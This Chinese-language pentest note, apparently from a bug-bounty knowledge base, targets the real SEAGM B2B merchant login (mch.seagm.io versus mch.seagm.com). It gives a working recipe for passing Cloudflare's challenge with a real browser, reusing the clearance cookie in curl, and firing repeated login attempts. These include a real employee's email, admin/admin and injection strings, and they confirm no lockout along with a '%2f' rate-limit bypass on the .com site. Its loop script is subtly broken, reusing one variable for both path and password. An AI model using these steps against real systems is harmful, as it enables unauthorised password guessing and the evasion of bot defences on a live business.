# mch.seagm.io B2B 后台登录零限频（与 mch.seagm.com 双层限频对照）

同一产品（Tuki B2B Dashboard，页面 title = `B2B Dashboard - SEAGM.com`）的两个部署，反自动化保护不一致：

| 部署 | 失败口令第 6 发 | 明文 `/login/` 前缀 | `%2f` 编码路径 |
|---|---|---|---|
| mch.seagm.com | 200/78B `Operation too frequent. Please try again later. (Er12)` | 429 + `retry-after:≈2625` | 绕过限频仍可打到处理器 |
| mch.seagm.io  | 200/43B `{"code":-1,"message":"Login error. (2001)"}` | 200（不限频） | 与明文完全一致 |

结论：`.io` 不是"绕过"，而是根本没有部署应用层二次限频/锁定 —— 在 `.com` 上已验证的 `@目标域` 邮箱豁免 + `/login%2f` 绕过，在 `.io` 上进一步放宽为"所有账号均无限频"。

## 前置条件

1. 目标在 Cloudflare Managed Challenge 之后：用真实浏览器过盾
   （xvfb + Playwright，`headless=False`，**不覆盖 UA**，原生 `Chrome/159`），打开 `https://mch.seagm.io/`，
   约 20s 后 title 变为 `B2B Dashboard - SEAGM.com`，取得 `Set-Cookie: cf_clearance=...; Domain=.seagm.io`。
2. `cf_clearance` 绑定**出口 IP + UA**：后续 curl 必须同出口、同 UA；换 IP 必须重新过盾。
3. 全程 `curl --noproxy '*'` 直连（走本机/平台代理会拿到拦截页 → 假 200 或假 429）。
4. 请求 `%2f` 路径时加 `--path-as-is`，否则 curl 会先把 `%2f` 归一化，测不出差异。

## 0) 确认过盾后应用层可达（不是 CF 挑战页）

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
CF='<cf_clearance 值>'
H='mch.seagm.io'

curl -sS --noproxy '*' -D - -o body.html \
  -H "User-Agent: $UA" -b "cf_clearance=$CF" \
  "https://$H/index.php"
```

判据：`HTTP/2 200`，`body.html` ≈ **3319B**，含
`<title>B2B Dashboard - SEAGM.com</title>`，`Set-Cookie: hitpoints_sess_id=...; path=/; domain=mch.seagm.io; secure; HttpOnly`，
表单 `action=/login/do`，字段 `username` / `password` / `Submit`。

> 别与 `.com` 混淆：`mch.seagm.com/index.php` 是 200 + `application/octet-stream` 的 **未执行源码**（≈1092B）；
> `.io` 这份是真正交给 PHP 渲染的页面。

## 1) 登录处理器接受未认证 POST（进入口令核验分支）

```bash
curl -sS --noproxy '*' -D - \
  -H "User-Agent: $UA" -b "cf_clearance=$CF" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=probe%40example.invalid&password=Zq7mK2x&resolution=1366x950' \
  "https://$H/login/do"
```

判据：`HTTP/2 200`，`content-type: text/json;charset=UTF-8`，
body 为 `{"code":-1,"message":"Login error. (2001)"}`（**43B**）。
不需要先取 `hitpoints_sess_id`（GET `/` 会下发，但非必需）。

## 2) 限频/锁定对照矩阵（核心判据）

串行 3–4s 一发，共 12 发，`/login%2fdo` 与 `/login/do` 交替，每次换一种 body：

- 空体
- 仅 `username`
- 仅 `password`
- 伪邮箱 `probe@example.invalid`
- `probe@<目标域>`
- 真实员工邮箱 + 假口令（1 次即可，别连打真人账号）
- `admin/admin`
- SQLi / 注入类载荷字符串
- 带 `resolution`
- 带 `Referer` + `Origin` + `X-Requested-With: XMLHttpRequest`
- 带从 `GET /` 拿到的 `hitpoints_sess_id` 会话 jar

```bash
for p in 'login%2fdo' 'login/do'; do
  curl -sS --noproxy '*' --path-as-is -o out.txt -w '%{http_code} %{size_download}\n' \
    -H "User-Agent: $UA" -b "cf_clearance=$CF" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "username=$u&password=$p&resolution=1366x950" \
    "https://$H/$p"
  sha256sum out.txt
  sleep 3
done
```

判据（实测结果）：**12/12 全部 HTTP 200 / 43B / sha256 前缀 `09e156f5b708a177` /
`{"code":-1,"message":"Login error. (2001)"}`**，响应头无 `429`、无 `Retry-After`、无 `Er12`；
`/login%2fdo` 与 `/login/do` 行为完全一致（→ 不是按原始 URI 匹配的中间件被绕过，而是没有该中间件）。

阳性对照（同一出口、同一 UA，打 `mch.seagm.com`）：
第 6 发失败登录即 200/78B `Operation too frequent. Please try again later. (Er12)`；
明文 `/login/` 前缀直接 `429 retry-after:≈2625`。

## 3) 影响定性与边界

- 成立的部分：登录入口无频率限制、无失败计数、无锁定、无验证码 → 任何过了 CF 托管挑战的客户端
  都可对 B2B 商户后台做无限次口令猜测；叠加已证的 `@目标域` 地址豁免与 `/login%2f` 绕过，
  `.io` 上是"任何账号均无限制"。
- 未证实的部分：本次未取得该实例有效账号，且对任意输入（空体 / 假口令 / 注入载荷）都返回同一
  `2001` 通用错误，**无法确认口令是否真的被核验**。因此影响上限只能写"防护缺失 + 可无限尝试"，
  不要写成"口令已被绕过"或"已爆破成功"。

## 4) 常见假阴性 / 失败原因

| 现象 | 原因 |
|---|---|
| 403 `cf-mitigated: challenge` | `cf_clearance` 失效（换了出口 IP / UA，或过期）→ 重新用真浏览器过盾 |
| 200 但拿到 CF 拦截 HTML | 走了本机/平台代理 → 加 `--noproxy '*'` |
| `%2f` 与明文结果一样、但你的目标是 .com 同款 | 先确认目标实例是否本来就没限频（本条的正是这种）；若目标有 Er12/429 则改走 `seagm-mch-login-pct2f-ratelimit-bypass` |
| 每发 body 长度/摘要漂移 | 拿到了动态错误页或 CDN 缓存，先重取 cf_clearance 再测 |

## 关联条目

- `seagm-mch-login-er12-per128-counter-ipv6-rotate-domain-exemp`：.com 的 Er12 按 /128 计数、域内邮箱豁免
- `seagm-mch-login-pct2f-ratelimit-bypass`：.com 的 %2f 绕过
- `seagm-mch-index-php-static-source-disclosure-tuki`：.com 的 /index.php 源码下发
